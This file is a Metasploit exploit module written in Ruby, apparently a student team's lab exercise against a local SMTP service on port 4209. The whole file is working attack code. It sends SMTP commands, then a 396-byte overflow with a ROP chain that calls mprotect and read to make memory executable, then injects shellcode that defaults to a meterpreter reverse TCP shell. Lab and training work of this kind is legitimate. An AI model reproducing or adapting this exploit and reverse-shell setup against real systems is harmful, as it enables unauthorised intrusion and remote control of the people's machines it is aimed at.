class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  OFFSET   = 396
  MPROTECT = 0x0807eca0
  READ     = 0x0807d730
  POP3RET  = 0x0807fbfc
  BSSPAGE  = 0x08110000
  BSSSC    = 0x08110800
  PAGELEN  = 0x1000
  PROT     = 7
  SCLEN    = 0x400

  def initialize(info = {})
    super(update_info(info,
      'Name'    => 'SMTP Buffer Overflow ret2mprotect (Equipo 09) - local',
      'Author'  => ['Equipo 09'],
      'License' => MSF_LICENSE,
      'Platform' => 'linux',
      'Arch'    => ARCH_X86,
      'Payload' => { 'Space' => SCLEN, 'BadChars' => '' },
      'DefaultOptions' => {
        'PAYLOAD'  => 'linux/x86/meterpreter/reverse_tcp',
        'LHOST'    => '127.0.0.1',
        'WfsDelay' => 10
      }
    ))
    register_options([ Opt::RHOST('127.0.0.1'), Opt::RPORT(4209) ])
  end

  def exploit
    rop = [ MPROTECT, POP3RET, BSSPAGE, PAGELEN, PROT,
            READ,     POP3RET, 0,       BSSSC,   SCLEN,
            BSSSC ].pack('V*')

    connect
    ['MAIL FROM: a', 'RCPT TO: b', 'DATA'].each do |cmd|
      sock.put(cmd + "\n")
      sock.get_once(-1, 3)
    end

    sock.put('A' * OFFSET + rop + "\n.\n")
    Rex.sleep(0.5)
    sock.put(payload.encoded)
    handler
  end
end
